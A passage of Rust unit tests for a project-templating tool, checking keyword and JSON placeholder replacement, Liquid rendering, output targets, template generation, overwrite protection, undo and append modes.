        assert!(result.is_empty());
        assert!(!keywords.contains_key("{{$PROJECTNAME}}"));
    }

    #[test]
    fn prepare_file_content_replaces_keywords_without_liquid() {
        let mut keywords = HashMap::new();
        keywords.insert("{{$TEST}}".to_string(), "value".to_string());
        let options = Options {
            git: false,
            use_liquid: None,
            json_data: None,
            project_root: String::new(),
        };

        let (path, content) = Template::prepare_file_content(
            "Hello {{$TEST}}",
            "out.txt",
            &keywords,
            &options,
            &liquid::Object::new(),
        )
        .unwrap();

        assert_eq!(path, "out.txt");
        assert_eq!(content, "Hello value");
    }

    #[test]
    fn prepare_file_content_applies_liquid_when_enabled() {
        let keywords = HashMap::new();
        let options = Options {
            git: false,
            use_liquid: Some(true),
            json_data: None,
            project_root: String::new(),
        };

        let (_path, content) = Template::prepare_file_content(
            "{{ 'spark' | upcase }}",
            "out.txt",
            &keywords,
            &options,
            &liquid::Object::new(),
        )
        .unwrap();

        assert_eq!(content, "SPARK");
    }

    #[test]
    fn prepare_file_content_replaces_keywords_before_liquid() {
        // Correct order: spark placeholders are replaced first, then Liquid runs.
        // If Liquid ran first, `{{ "{{$ITEM}}" | upcase }}` would become `{{$ITEM}}`
        // and the final value would stay lowercase after keyword replacement.
        let mut keywords = HashMap::new();
        keywords.insert("{{$ITEM}}".to_string(), "hello".to_string());
        let options = Options {
            git: false,
            use_liquid: Some(true),
            json_data: None,
            project_root: String::new(),
        };

        let (_path, content) = Template::prepare_file_content(
            r#"{{ "{{$ITEM}}" | upcase }}"#,
            "out.txt",
            &keywords,
            &options,
            &liquid::Object::new(),
        )
        .unwrap();

        assert_eq!(content, "HELLO");
    }

    #[test]
    fn extract_resolves_json_then_replaces_then_applies_liquid() {
        let out_dir_tmp = tempfile::tempdir().unwrap();
        let out_dir = out_dir_tmp.path().to_path_buf();

        let out_file = out_dir.join("out.txt");
        let mut template = Template {
            info: None,
            options: Some(Options {
                git: false,
                use_liquid: Some(true),
                json_data: Some(serde_json::json!({ "name": "spark" })),
                project_root: String::new(),
            }),
            hooks: None,
            files: Some(vec![File::new(
                out_file.to_string_lossy().to_string(),
                // JSON resolve → keyword replace → Liquid filter
                r#"{% for i in (1..3) %}{{ "{{$.name}}" | upcase }}-{{ i }} {% endfor %}"#.into(),
            )]),
        };

        let mut keywords = HashMap::new();
        template.extract(&mut keywords).unwrap();

        let content = fs::read_to_string(&out_file).unwrap();
        assert_eq!(content, "SPARK-1 SPARK-2 SPARK-3 ");
    }

    #[test]
    fn output_target_file_write_creates_parent_directories() {
        // Directory creation moved from prepare_file_content into
        // OutputTarget::File::write – verify the end-to-end behaviour.
        let sub_dir_tmp = tempfile::tempdir().unwrap();
        let sub_dir = sub_dir_tmp.path().to_path_buf();
        let file_path = sub_dir.join("nested").join("test.txt");

        let keywords = HashMap::new();
        let options = Options {
            git: false,
            use_liquid: None,
            json_data: None,
            project_root: String::new(),
        };

        let (path, content) = Template::prepare_file_content(
            "hi",
            &file_path.to_string_lossy(),
            &keywords,
            &options,
            &liquid::Object::new(),
        )
        .unwrap();

        assert_eq!(path, file_path.to_string_lossy());
        assert_eq!(content, "hi");

        // prepare_file_content no longer creates dirs; OutputTarget::write does.
        OutputTarget::from_path(&path).write(&content).unwrap();
        assert!(file_path.parent().unwrap().is_dir());
        assert!(file_path.is_file());
    }

    #[test]
    fn extract_with_no_files_succeeds() {
        let mut template = Template {
            info: None,
            options: Some(Options {
                git: false,
                use_liquid: None,
                json_data: None,
                project_root: String::new(),
            }),
            hooks: None,
            files: Some(vec![]),
        };
        let mut keywords = HashMap::new();
        assert!(template.extract(&mut keywords).is_ok());
    }

    #[test]
    fn extract_writes_files_with_keyword_replacement() {
        let out_dir_tmp = tempfile::tempdir().unwrap();
        let out_dir = out_dir_tmp.path().to_path_buf();
        fs::create_dir_all(&out_dir).unwrap();
        let out_file = out_dir.join("hello.txt");

        let mut template = Template {
            info: None,
            options: Some(Options {
                git: false,
                use_liquid: None,
                json_data: None,
                project_root: String::new(),
            }),
            hooks: None,
            files: Some(vec![File::new(
                out_file.to_string_lossy().to_string(),
                "Hello {{$NAME}}".into(),
            )]),
        };

        let mut keywords = HashMap::new();
        keywords.insert("{{$NAME}}".to_string(), "spark".to_string());

        template.extract(&mut keywords).unwrap();

        let written = fs::read_to_string(&out_file).unwrap();
        assert_eq!(written, "Hello spark");
    }

    #[test]
    fn extract_resolves_path_placeholders_before_replacement() {
        // Regression: after PROJECTNAME was set from the first file, later files used to
        // skip find_and_exec and replace/write paths before resolving JSON (or :read).
        let out_dir_tmp = tempfile::tempdir().unwrap();
        let out_dir = out_dir_tmp.path().to_path_buf();

        let first_path = format!("{}/{{{{$PROJECTNAME}}}}/first.txt", out_dir.display());
        let second_path = format!(
            "{}/{{{{$PROJECTNAME}}}}/{{{{$.module}}}}/second.txt",
            out_dir.display()
        );

        let mut template = Template {
            info: None,
            options: Some(Options {
                git: false,
                use_liquid: None,
                json_data: Some(serde_json::json!({ "module": "core" })),
                project_root: "{{$PROJECTNAME}}".into(),
            }),
            hooks: None,
            files: Some(vec![
                File::new(first_path, "first".into()),
                File::new(second_path, "second {{$.module}}".into()),
            ]),
        };

        let mut keywords = HashMap::new();
        keywords.insert("{{$PROJECTNAME}}".to_string(), "myapp".to_string());

        template.extract(&mut keywords).unwrap();

        let second_file = out_dir.join("myapp").join("core").join("second.txt");
        assert!(
            second_file.is_file(),
            "expected resolved path {:?}, placeholders were replaced too early",
            second_file
        );
        assert_eq!(fs::read_to_string(&second_file).unwrap(), "second core");

        let unresolved = out_dir
            .join("myapp")
            .join("{{$.module}}")
            .join("second.txt");
        assert!(
            !unresolved.exists(),
            "wrote unresolved path placeholder: {:?}",
            unresolved
        );
    }

    /// Realistic embedded TOML template used by JSON integration tests.
    fn embedded_json_template_toml(out_dir: &str) -> String {
        // The path is interpolated into a TOML basic string, where Windows
        // backslashes would be read as escape sequences (`\U` in `C:\Users`).
        let out_dir = out_dir.replace('\\', "/");
        format!(
            r#"
[info]
name = "json_demo"
author = "spark-tests"
description = "Embedded template for JSON integration tests"

[options]
git = false
use_liquid = false
project_root = "json_demo"

[[files]]
path = "{out}/{{{{$.project.slug}}}}/README.md"
content = """
# {{{{$.user.name}}}}'s Project

User ID: {{{{$.user.id}}}}
Email: {{{{$.user.email}}}}
Status: {{{{$.status[0]}}}}
"""

[[files]]
path = "{out}/{{{{$.project.slug}}}}/src/{{{{$.user.id}}}}.txt"
content = """
package {{{{$.project.slug}}}}
owner = {{{{$.user.name}}}}
"""
"#,
            out = out_dir
        )
    }

    fn embedded_json_data() -> serde_json::Value {
        serde_json::json!({
            "user": {
                "id": "12345",
                "name": "John Doe",
                "email": "john.doe@example.com"
            },
            "project": {
                "slug": "demo_app"
            },
            "status": ["200 OK"]
        })
    }

    #[test]
    fn extract_from_embedded_template_with_json_data() {
        let out_dir_tmp = tempfile::tempdir().unwrap();
        let out_dir = out_dir_tmp.path().to_path_buf();

        let toml_str = embedded_json_template_toml(&out_dir.to_string_lossy());
        let mut template: Template =
            toml::from_str(&toml_str).expect("embedded template should parse");

        let mut options = template.dump_options().unwrap_or_default();
        options.set_json(embedded_json_data());
        options.use_liquid = Some(false);
        template.set_options(options);

        let mut keywords = HashMap::new();
        template.extract(&mut keywords).unwrap();

        let readme = out_dir.join("demo_app").join("README.md");
        let profile = out_dir.join("demo_app").join("src").join("12345.txt");

        assert!(readme.is_file(), "missing README at {:?}", readme);
        assert!(profile.is_file(), "missing profile at {:?}", profile);

        let readme_content = fs::read_to_string(&readme).unwrap();
        assert!(readme_content.contains("# John Doe's Project"));
        assert!(readme_content.contains("User ID: 12345"));
        assert!(readme_content.contains("Email: john.doe@example.com"));
        assert!(readme_content.contains("Status: 200 OK"));

        let profile_content = fs::read_to_string(&profile).unwrap();
        assert!(profile_content.contains("package demo_app"));
        assert!(profile_content.contains("owner = John Doe"));
    }

    #[test]
    fn extract_reads_json_from_file_like_cli() {
        let out_dir_tmp = tempfile::tempdir().unwrap();
        let out_dir = out_dir_tmp.path().to_path_buf();
        fs::create_dir_all(&out_dir).unwrap();

        let json_path = out_dir.join("data.json");
        fs::write(
            &json_path,
            r#"{
                "user": { "id": "99", "name": "Ada", "email": "ada@example.com" },
                "project": { "slug": "from_file" },
                "status": ["201 Created"]
            }"#,
        )
        .unwrap();

        let json_data: serde_json::Value =
            serde_json::from_str(&fs::read_to_string(&json_path).unwrap()).unwrap();

        let toml_str = embedded_json_template_toml(&out_dir.to_string_lossy());
        let mut template: Template = toml::from_str(&toml_str).unwrap();

        let mut options = template.dump_options().unwrap_or_default();
        options.set_json(json_data);
        options.use_liquid = Some(false);
        template.set_options(options);

        let mut keywords = HashMap::new();
        template.extract(&mut keywords).unwrap();

        let readme = out_dir.join("from_file").join("README.md");
        let content = fs::read_to_string(&readme).expect("README should be written");
        assert!(content.contains("# Ada's Project"));
        assert!(content.contains("User ID: 99"));
        assert!(content.contains("Status: 201 Created"));

        let src_file = out_dir.join("from_file").join("src").join("99.txt");
        assert!(src_file.is_file());
    }

    #[test]
    fn template_parses_embedded_json_data_option_from_toml() {
        let toml_str = r#"
[info]
name = "with_json"

[options]
git = false
use_liquid = false
project_root = "proj"

[options.json_data]
status = ["ok"]

[options.json_data.user]
id = "1"
name = "Neo"

[[files]]
path = "ignored.txt"
content = "x"
"#;
        let template: Template =
            toml::from_str(toml_str).expect("toml with json_data should parse");
        let options = template.options.expect("options present");
        let json = options.json_data.expect("json_data present");
        assert_eq!(json["user"]["name"], "Neo");
        assert_eq!(json["status"][0], "ok");
    }

    #[test]
    fn template_parses_options_with_omitted_optional_fields() {
        let toml_str = r#"
[options]
use_liquid = false

[options.json_data.user]
name = "Trinity"

[[files]]
path = "out.txt"
content = "hello"
"#;
        let template: Template =
            toml::from_str(toml_str).expect("should parse without project_root or git");
        let options = template.options.expect("options present");
        assert!(!options.git);
        assert_eq!(options.project_root, "");
        assert_eq!(options.use_liquid, Some(false));
    }

    /// Scenario 5 — `--from="PROJECTNAME=myapp"` skips the interactive prompt.
    ///
    /// `main()` pre-inserts the value into `keywords` before calling `extract()`.
    /// When `{{$PROJECTNAME}}` is already set and non-empty, `handle_project_name`
    /// must use it directly and must NOT call `prompt()`.
    ///
    /// We verify this by passing a pre-set keywords map and asserting that:
    /// 1. `extract()` succeeds without blocking on stdin.
    /// 2. Files are resolved to the pre-set project-name path (`myapp/...`).
    /// 3. No unresolved `{{$PROJECTNAME}}` literal appears in any written path.
    #[test]
    fn extract_with_from_flag_skips_projectname_prompt() {
        let out_dir_tmp = tempfile::tempdir().unwrap();
        let out_dir = out_dir_tmp.path().to_path_buf();

        let file_path = format!("{}/{{{{$PROJECTNAME}}}}/README.md", out_dir.display());

        let mut template = Template {
            info: None,
            options: Some(Options {
                git: false,
                use_liquid: None,
                json_data: None,
                project_root: "{{$PROJECTNAME}}".into(),
            }),
            hooks: None,
            files: Some(vec![File::new(file_path, "# {{$PROJECTNAME}}".into())]),
        };

        // Pre-populate PROJECTNAME exactly as main() does when --from is given.
        let mut keywords = HashMap::new();
        keywords.insert("{{$PROJECTNAME}}".to_string(), "myapp".to_string());

        // Must not block waiting for stdin — PROJECTNAME is already set.
        template.extract(&mut keywords).unwrap();

        let readme = out_dir.join("myapp").join("README.md");
        assert!(
            readme.is_file(),
            "--from should resolve {{{{$PROJECTNAME}}}} to 'myapp', expected {:?}",
            readme
        );
        let content = fs::read_to_string(&readme).unwrap();
        assert_eq!(
            content, "# myapp",
            "content should have PROJECTNAME replaced with 'myapp'"
        );

        // No unresolved placeholder written to disk.
        let unresolved = out_dir.join("{{$PROJECTNAME}}").join("README.md");
        assert!(
            !unresolved.exists(),
            "unresolved placeholder path must not exist: {:?}",
            unresolved
        );
    }

    #[test]
    fn extract_uses_json_data_embedded_in_template_options() {
        let out_dir_tmp = tempfile::tempdir().unwrap();
        let out_dir = out_dir_tmp.path().to_path_buf();

        let toml_str = format!(
            r#"
[info]
name = "toml_json"

[options]
git = false
use_liquid = false
project_root = "proj"

[options.json_data]
status = ["embedded"]

[options.json_data.user]
id = "7"
name = "Trinity"
email = "trinity@matrix"

[options.json_data.project]
slug = "matrix"

[[files]]
path = "{out}/{{{{$.project.slug}}}}/hello.txt"
content = """
Hello {{{{$.user.name}}}} ({{{{$.user.id}}}})
Status: {{{{$.status[0]}}}}
"""
"#,
            out = out_dir.display().to_string().replace('\\', "/")
        );

        let mut template: Template = toml::from_str(&toml_str).unwrap();
        let mut keywords = HashMap::new();
        template.extract(&mut keywords).unwrap();

        let hello = out_dir.join("matrix").join("hello.txt");
        let content = fs::read_to_string(&hello).unwrap();
        assert_eq!(content, "Hello Trinity (7)\nStatus: embedded\n");
    }

    // ── OutputTarget integration via extract() ───────────────────────────────

    /// Calling extract() with `path = "stdout://"` must succeed and must NOT
    /// write any file to the filesystem.
    #[test]
    fn extract_stdout_target_does_not_write_file() {
        let mut template = Template {
            info: None,
            options: Some(Options {
                git: false,
                use_liquid: None,
                json_data: None,
                project_root: String::new(),
            }),
            hooks: None,
            files: Some(vec![File::new(
                "stdout://".into(),
                "Hello {{$GREETING}}".into(),
            )]),
        };

        let mut keywords = HashMap::new();
        keywords.insert("{{$GREETING}}".to_string(), "world".to_string());

        // Must succeed – stdout is a valid target.
        assert!(template.extract(&mut keywords).is_ok());

        // Verify no file named "stdout:" or "stdout://" was created anywhere
        // reachable from the current directory.
        assert!(!std::path::Path::new("stdout:").exists());
        assert!(!std::path::Path::new("stdout://").exists());
    }

    /// Calling extract() with `path = "stderr://"` must succeed without
    /// creating a filesystem entry.
    #[test]
    fn extract_stderr_target_does_not_write_file() {
        let mut template = Template {
            info: None,
            options: Some(Options {
                git: false,
                use_liquid: None,
                json_data: None,
                project_root: String::new(),
            }),
            hooks: None,
            files: Some(vec![File::new(
                "stderr://".into(),
                "error: {{$MSG}}".into(),
            )]),
        };

        let mut keywords = HashMap::new();
        keywords.insert("{{$MSG}}".to_string(), "something went wrong".to_string());

        assert!(template.extract(&mut keywords).is_ok());
        assert!(!std::path::Path::new("stderr:").exists());
        assert!(!std::path::Path::new("stderr://").exists());
    }

    /// `file://` prefix is stripped and the content is written to the
    /// filesystem path that follows.
    #[test]
    fn extract_file_scheme_writes_to_disk() {
        let out_dir_tmp = tempfile::tempdir().unwrap();
        let out_dir = out_dir_tmp.path().to_path_buf();
        fs::create_dir_all(&out_dir).unwrap();

        let file_path = out_dir.join("result.txt");
        let raw_path = format!("file://{}", file_path.display());

        let mut template = Template {
            info: None,
            options: Some(Options {
                git: false,
                use_liquid: None,
                json_data: None,
                project_root: String::new(),
            }),
            hooks: None,
            files: Some(vec![File::new(raw_path, "content via file://".into())]),
        };

        let mut keywords = HashMap::new();
        template.extract(&mut keywords).unwrap();

        assert!(file_path.is_file(), "file:// target must write to disk");
        assert_eq!(
            fs::read_to_string(&file_path).unwrap(),
            "content via file://"
        );
    }

    /// Keywords are replaced before dispatching to stdout://.
    #[test]
    fn extract_stdout_applies_keyword_replacement() {
        // We cannot capture stdout in a unit test without additional deps,
        // but we can verify that extract() returns Ok (not Err) when keywords
        // are present, proving the replacement+dispatch pipeline ran to
        // completion without errors.
        let mut template = Template {
            info: None,
            options: Some(Options {
                git: false,
                use_liquid: None,
                json_data: None,
                project_root: String::new(),
            }),
            hooks: None,
            files: Some(vec![File::new(
                "stdout://".into(),
                "project: {{$NAME}} by {{$AUTHOR}}".into(),
            )]),
        };

        let mut keywords = HashMap::new();
        keywords.insert("{{$NAME}}".to_string(), "spark".to_string());
        keywords.insert("{{$AUTHOR}}".to_string(), "pwnxpl0it".to_string());

        assert!(template.extract(&mut keywords).is_ok());
    }

    /// Liquid is applied before dispatching to stderr://.
    #[test]
    fn extract_stderr_applies_liquid() {
        let mut template = Template {
            info: None,
            options: Some(Options {
                git: false,
                use_liquid: Some(true),
                json_data: None,
                project_root: String::new(),
            }),
            hooks: None,
            files: Some(vec![File::new(
                "stderr://".into(),
                "{{ 'warn' | upcase }}".into(),
            )]),
        };

        let mut keywords = HashMap::new();
        assert!(template.extract(&mut keywords).is_ok());
    }

    /// A mix of protocol and filesystem targets in one template works
    /// correctly: the filesystem file is written, stdout/stderr are not.
    #[test]
    fn extract_mixed_targets_file_and_stdout() {
        let out_dir_tmp = tempfile::tempdir().unwrap();
        let out_dir = out_dir_tmp.path().to_path_buf();
        fs::create_dir_all(&out_dir).unwrap();

        let file_path = out_dir.join("notes.txt");

        let mut template = Template {
            info: None,
            options: Some(Options {
                git: false,
                use_liquid: None,
                json_data: None,
                project_root: String::new(),
            }),
            hooks: None,
            files: Some(vec![
                File::new(
                    file_path.to_string_lossy().to_string(),
                    "filesystem content".into(),
                ),
                File::new("stdout://".into(), "stdout content".into()),
                File::new("stderr://".into(), "stderr content".into()),
            ]),
        };

        let mut keywords = HashMap::new();
        template.extract(&mut keywords).unwrap();

        // Filesystem file must exist with correct content.
        assert!(file_path.is_file());
        assert_eq!(
            fs::read_to_string(&file_path).unwrap(),
            "filesystem content"
        );

        // No spurious files for the protocol paths.
        assert!(!std::path::Path::new("stdout:").exists());
        assert!(!std::path::Path::new("stderr:").exists());
    }

    #[test]
    fn extract_does_not_form_synthetic_placeholder_across_content_and_path() {
        let out_dir_tmp = tempfile::tempdir().unwrap();
        let out_dir = out_dir_tmp.path().to_path_buf();
        fs::create_dir_all(&out_dir).unwrap();

        let out_file = out_dir.join("file.txt");
        let file_path = out_file.to_string_lossy().to_string();

        let mut template = Template {
            info: None,
            options: Some(Options {
                git: false,
                use_liquid: None,
                json_data: None,
                project_root: String::new(),
            }),
            // content ends with "{{$" and path starts with a string ending in "}}"
            // Neither is a valid placeholder on its own.
            hooks: None,
            files: Some(vec![File::new(file_path.clone(), "Hello {{$".into())]),
        };

        let mut keywords = HashMap::new();
        template.extract(&mut keywords).unwrap();

        // The keywords map should not contain any synthetic key created across
        // the boundary. The template's own `[info]`/`[options]` metadata tokens
        // are seeded legitimately, so ignore those.
        let synthetic: Vec<&String> = keywords
            .keys()
            .filter(|k| k.starts_with("{{$") && k.ends_with("}}"))
            .filter(|k| {
                !matches!(
                    k.as_str(),
                    "{{$INFO_NAME}}"
                        | "{{$INFO_AUTHOR}}"
                        | "{{$INFO_DESCRIPTION}}"
                        | "{{$OPTIONS_GIT}}"
                        | "{{$OPTIONS_USE_LIQUID}}"
                )
            })
            .collect();
        assert!(
            synthetic.is_empty(),
            "unexpected synthetic placeholder keys: {synthetic:?}"
        );
    }

    #[test]
    fn generate_filters_binary_file_with_nul_after_1024_bytes() {
        let src_tmp = tempfile::tempdir().unwrap();
        let src = src_tmp.path();
        let temp_bin_file = src.join("spark_test_nul_after_1024.bin");
        let temp_invalid_utf8 = src.join("spark_test_invalid_utf8.dat");
        let temp_txt_file = src.join("spark_test_valid_text.txt");
        let dest_tmp = tempfile::tempdir().unwrap();
        let dest_file = dest_tmp.path().join("spark_test_generated_template.toml");

        // Create a binary file with NUL byte past 1024 bytes
        let mut bin_data = vec![b'a'; 1500];
        bin_data[1200] = 0;
        fs::write(&temp_bin_file, &bin_data).unwrap();

        // Create an invalid UTF-8 binary file
        fs::write(&temp_invalid_utf8, [0xFF, 0xFE, 0xFD]).unwrap();

        // Create a valid text file
        fs::write(&temp_txt_file, "valid text content").unwrap();

        let res = Template::generate_from(src, dest_file.to_str().unwrap());
        assert!(res.is_ok());

        let generated_content = fs::read_to_string(&dest_file).unwrap();
        let parsed: Template = toml::from_str(&generated_content).unwrap();
        let files = parsed.files.unwrap_or_default();

        assert!(
            !files
                .iter()
                .any(|f| f.path.contains("spark_test_nul_after_1024.bin")),
            "Binary file with NUL past 1024 bytes should be filtered out"
        );
        assert!(
            !files
                .iter()
                .any(|f| f.path.contains("spark_test_invalid_utf8.dat")),
            "Invalid UTF-8 file should be filtered out"
        );
        assert!(
            files
                .iter()
                .any(|f| f.path.contains("spark_test_valid_text.txt")),
            "Valid text file should be included in generated template"
        );
    }

    #[test]
    fn show_info_tolerates_partial_info() {
        let template =
            Template::builder().with_info(Information::new(Some("only-name".into()), None, None));
        // Must not panic.
        Template::show_info(&template);
        let summary = template.info_summary().unwrap();
        assert!(summary.contains("only-name"));
        assert!(!summary.contains("Description"));
        assert!(!summary.contains("Author"));
    }

    #[test]
    fn info_summary_is_none_without_info() {
        assert!(Template::builder().info_summary().is_none());
        let empty = Template::builder().with_info(Information::new(None, None, None));
        assert!(empty.info_summary().is_none());
    }

    #[test]
    fn template_parse_via_fromstr() {
        let template: Template = "[[files]]\npath='a'\ncontent='b'".parse().unwrap();
        assert_eq!(template.files.unwrap()[0].path, "a");
        assert!("[[files".parse::<Template>().is_err());
    }

    #[test]
    fn render_emits_literal_placeholder_for_escaped_token() {
        let template = Template::builder()
            .with_options(Options {
                use_liquid: Some(false),
                ..Options::default()
            })
            .with_file(File::create(
                "{{$$DIR}}/x.txt",
                "keep {{$$NAME:read}} but replace {{$NAME}}",
            ));
        let ctx = Context::new().with_var("NAME", "v").non_interactive();
        let rendered = template.render(&ctx).unwrap();
        assert_eq!(rendered[0].path, "{{$DIR}}/x.txt");
        assert_eq!(rendered[0].content, "keep {{$NAME:read}} but replace v");
    }

    #[test]
    fn metadata_keywords_includes_present_info_and_options() {
        let info = Some(Information::new(
            Some("demo".into()),
            Some("pwn".into()),
            Some("a demo".into()),
        ));
        let options = Options {
            git: true,
            use_liquid: Some(true),
            json_data: None,
            project_root: String::new(),
        };
        let map: HashMap<String, String> = Template::metadata_keywords(&info, &options)
            .into_iter()
            .collect();
        assert_eq!(map.get("{{$INFO_NAME}}").map(String::as_str), Some("demo"));
        assert_eq!(map.get("{{$INFO_AUTHOR}}").map(String::as_str), Some("pwn"));
        assert_eq!(
            map.get("{{$INFO_DESCRIPTION}}").map(String::as_str),
            Some("a demo")
        );
        assert_eq!(
            map.get("{{$OPTIONS_GIT}}").map(String::as_str),
            Some("true")
        );
        assert_eq!(
            map.get("{{$OPTIONS_USE_LIQUID}}").map(String::as_str),
            Some("true")
        );
    }

    #[test]
    fn metadata_keywords_omits_absent_info_fields() {
        let info = Some(Information::new(Some("demo".into()), None, None));
        let pairs = Template::metadata_keywords(&info, &Options::default());
        let keys: Vec<&str> = pairs.iter().map(|(k, _)| k.as_str()).collect();
        assert!(keys.contains(&"{{$INFO_NAME}}"));
        assert!(!keys.contains(&"{{$INFO_AUTHOR}}"));
        assert!(!keys.contains(&"{{$INFO_DESCRIPTION}}"));
        // `[options]` tokens are always present; git defaults to false.
        let map: HashMap<String, String> = pairs.into_iter().collect();
        assert_eq!(
            map.get("{{$OPTIONS_GIT}}").map(String::as_str),
            Some("false")
        );
    }

    #[test]
    fn render_exposes_template_metadata_as_keywords() {
        let template = Template::builder()
            .with_info(Information::new(
                Some("demo".into()),
                Some("pwn".into()),
                None,
            ))
            .with_options(Options {
                git: true,
                use_liquid: Some(false),
                json_data: None,
                project_root: String::new(),
            })
            .with_file(File::create(
                "out.txt",
                "{{$INFO_NAME}} by {{$INFO_AUTHOR}} (git={{$OPTIONS_GIT}})",
            ));
        let ctx = Context::new().non_interactive();
        let rendered = template.render(&ctx).unwrap();
        assert_eq!(rendered[0].content, "demo by pwn (git=true)");
    }

    #[test]
    fn render_lets_supplied_value_override_metadata_keyword() {
        let template = Template::builder()
            .with_info(Information::new(Some("from-info".into()), None, None))
            .with_options(Options {
                use_liquid: Some(false),
                ..Options::default()
            })
            .with_file(File::create("out.txt", "{{$INFO_NAME}}"));
        let ctx = Context::new()
            .with_var("INFO_NAME", "from-cli")
            .non_interactive();
        let rendered = template.render(&ctx).unwrap();
        assert_eq!(rendered[0].content, "from-cli");
    }

    #[test]
    fn render_exposes_template_metadata_as_liquid_globals() {
        let template = Template::builder()
            .with_info(Information::new(Some("demo".into()), None, None))
            .with_options(Options {
                git: true,
                use_liquid: Some(true),
                json_data: None,
                project_root: String::new(),
            })
            .with_file(File::create(
                "out.txt",
                "{% if options.git %}git-on{% else %}git-off{% endif %} {{ info.name | upcase }}",
            ));
        let ctx = Context::new().non_interactive();
        let rendered = template.render(&ctx).unwrap();
        assert_eq!(rendered[0].content, "git-on DEMO");
    }

    #[test]
    fn generate_escapes_placeholders_in_captured_files() {
        let dir_tmp = tempfile::tempdir().unwrap();
        let dir = dir_tmp.path().to_path_buf();
        fs::create_dir_all(&dir).unwrap();
        fs::write(dir.join("tpl.txt"), "hello {{$WORLD}}").unwrap();

        let dest = dir.join("out.toml");
        Template::generate_from(&dir, &dest.to_string_lossy()).unwrap();

        let generated = fs::read_to_string(&dest).unwrap();
        assert!(generated.contains("hello {{$$WORLD}}"), "{generated}");
        let parsed: Template = generated.parse().unwrap();
        assert_eq!(parsed.files.unwrap()[0].path, "tpl.txt");
    }

    #[test]
    fn generate_from_with_writes_supplied_options() {
        let dir_tmp = tempfile::tempdir().unwrap();
        let dir = dir_tmp.path().to_path_buf();
        fs::create_dir_all(&dir).unwrap();
        fs::write(dir.join("main.rs"), "fn main() {}").unwrap();

        let dest = dir.join("out.toml");
        let options = Options {
            git: true,
            use_liquid: Some(true),
            json_data: None,
            project_root: "{{$PROJECTNAME}}".into(),
        };
        Template::generate_from_with(&dir, &dest.to_string_lossy(), Some(options)).unwrap();

        let parsed: Template = fs::read_to_string(&dest).unwrap().parse().unwrap();
        let options = parsed.options.expect("generated [options] table");
        assert!(options.git);
        assert_eq!(options.use_liquid, Some(true));
        assert_eq!(options.project_root, "{{$PROJECTNAME}}");
    }

    #[test]
    fn generate_from_without_options_omits_table() {
        let dir_tmp = tempfile::tempdir().unwrap();
        let dir = dir_tmp.path().to_path_buf();
        fs::create_dir_all(&dir).unwrap();
        fs::write(dir.join("main.rs"), "fn main() {}").unwrap();

        let dest = dir.join("out.toml");
        Template::generate_from(&dir, &dest.to_string_lossy()).unwrap();

        let generated = fs::read_to_string(&dest).unwrap();
        assert!(!generated.contains("[options]"), "{generated}");
    }

    #[test]
    fn extract_refuses_to_overwrite_without_force() {
        let dir_tmp = tempfile::tempdir().unwrap();
        let dir = dir_tmp.path().to_path_buf();
        fs::create_dir_all(&dir).unwrap();
        let target = dir.join("README.md");
        fs::write(&target, "precious").unwrap();

        let template = Template::builder().with_file(File::create(
            target.to_string_lossy().to_string(),
            "clobbered",
        ));

        // Absolute tempdir path, so allow_outside(true) to exercise the
        // FileExists guard rather than the escape guard.
        let ctx = Context::new().non_interactive().allow_outside(true);
        let err = template.extract_with_context(&ctx).unwrap_err();
        assert!(matches!(err, Error::FileExists(ref files) if files.len() == 1));
        assert_eq!(fs::read_to_string(&target).unwrap(), "precious");

        let ctx = Context::new()
            .non_interactive()
            .force(true)
            .allow_outside(true);
        template.extract_with_context(&ctx).unwrap();
        assert_eq!(fs::read_to_string(&target).unwrap(), "clobbered");
    }

    #[test]
    fn extract_with_undo_reverses_creation_and_overwrite() {
        let dir_tmp = tempfile::tempdir().unwrap();
        let dir = dir_tmp.path().to_path_buf();
        fs::create_dir_all(&dir).unwrap();

        // One file already exists (will be overwritten), one is brand new.
        let existing = dir.join("existing.txt");
        let created = dir.join("nested").join("created.txt");
        fs::write(&existing, "ORIGINAL").unwrap();

        let template = Template::builder()
            .with_file(File::create(
                existing.to_string_lossy().to_string(),
                "REPLACED",
            ))
            .with_file(File::create(
                created.to_string_lossy().to_string(),
                "brand new",
            ));

        let ctx = Context::new()
            .non_interactive()
            .force(true)
            .allow_outside(true);
        let (_rendered, undo, _root) = template.extract_with_undo(&ctx).unwrap();

        // Both writes happened.
        assert_eq!(fs::read_to_string(&existing).unwrap(), "REPLACED");
        assert_eq!(fs::read_to_string(&created).unwrap(), "brand new");
        assert_eq!(undo.entries.len(), 2);

        // The `nested/` directory had to be created for `created.txt`, so it is
        // recorded for removal; the pre-existing `dir` is not.
        let nested = dir.join("nested");
        assert!(
            undo.created_dirs.contains(&nested),
            "newly created dir should be recorded"
        );
        assert!(
            !undo.created_dirs.contains(&dir),
            "pre-existing dir must not be recorded"
        );

        // Undo restores the overwritten file, deletes the created one, and
        // removes the now-empty directory it had to create.
        let report = undo.apply();
        assert_eq!(report.restored, 1);
        assert_eq!(report.deleted, 1);
        assert_eq!(report.removed_dirs, 1);
        assert!(report.errors.is_empty());
        assert_eq!(fs::read_to_string(&existing).unwrap(), "ORIGINAL");
        assert!(!created.exists());
        assert!(!nested.exists(), "created directory should be removed");
        assert!(dir.exists(), "pre-existing directory must survive");
    }

    #[test]
    fn extract_with_undo_ignores_non_file_sinks() {
        let template = Template::builder().with_file(File::create("stdout://", "just printed"));
        let (_rendered, undo, _root) = template
            .extract_with_undo(&Context::new().non_interactive())
            .unwrap();
        assert!(undo.is_empty(), "stdout:// has nothing to undo");
    }

    #[test]
    fn extract_append_mode_merges_into_existing_file_without_force() {
        // The whole point of a patch mode: edit a file that already exists,
        // without --force and without clobbering the original content.
        let dir_tmp = tempfile::tempdir().unwrap();
        let dir = dir_tmp.path().to_path_buf();
        let target = dir.join("CLAUDE.md");
        fs::write(&target, "# Existing rules\n- keep secrets safe\n").unwrap();

        let template = Template::builder().with_file(
            File::create(
                target.to_string_lossy().to_string(),
                "## Added by template\n- always run tests",
            )
            .with_mode(FileMode::Append),
        );

        // No force needed; append is non-destructive. allow_outside(true)
        // because the target is an absolute tempdir path.
        template
            .extract_with_context(&Context::new().non_interactive().allow_outside(true))
            .unwrap();

        assert_eq!(
            fs::read_to_string(&target).unwrap(),
            "# Existing rules\n- keep secrets safe\n## Added by template\n- always run tests"
        );
    }

    #[test]
    fn extract_patch_mode_propagates_unreadable_destination() {
        // A read failure on the destination must NOT be treated as "no content"
        // (that would overwrite the file with just the fragment). Using a
        // directory as the destination is a portable way to force a read error
        // that is not NotFound.
        let dir_tmp = tempfile::tempdir().unwrap();
        let dir = dir_tmp.path().to_path_buf();
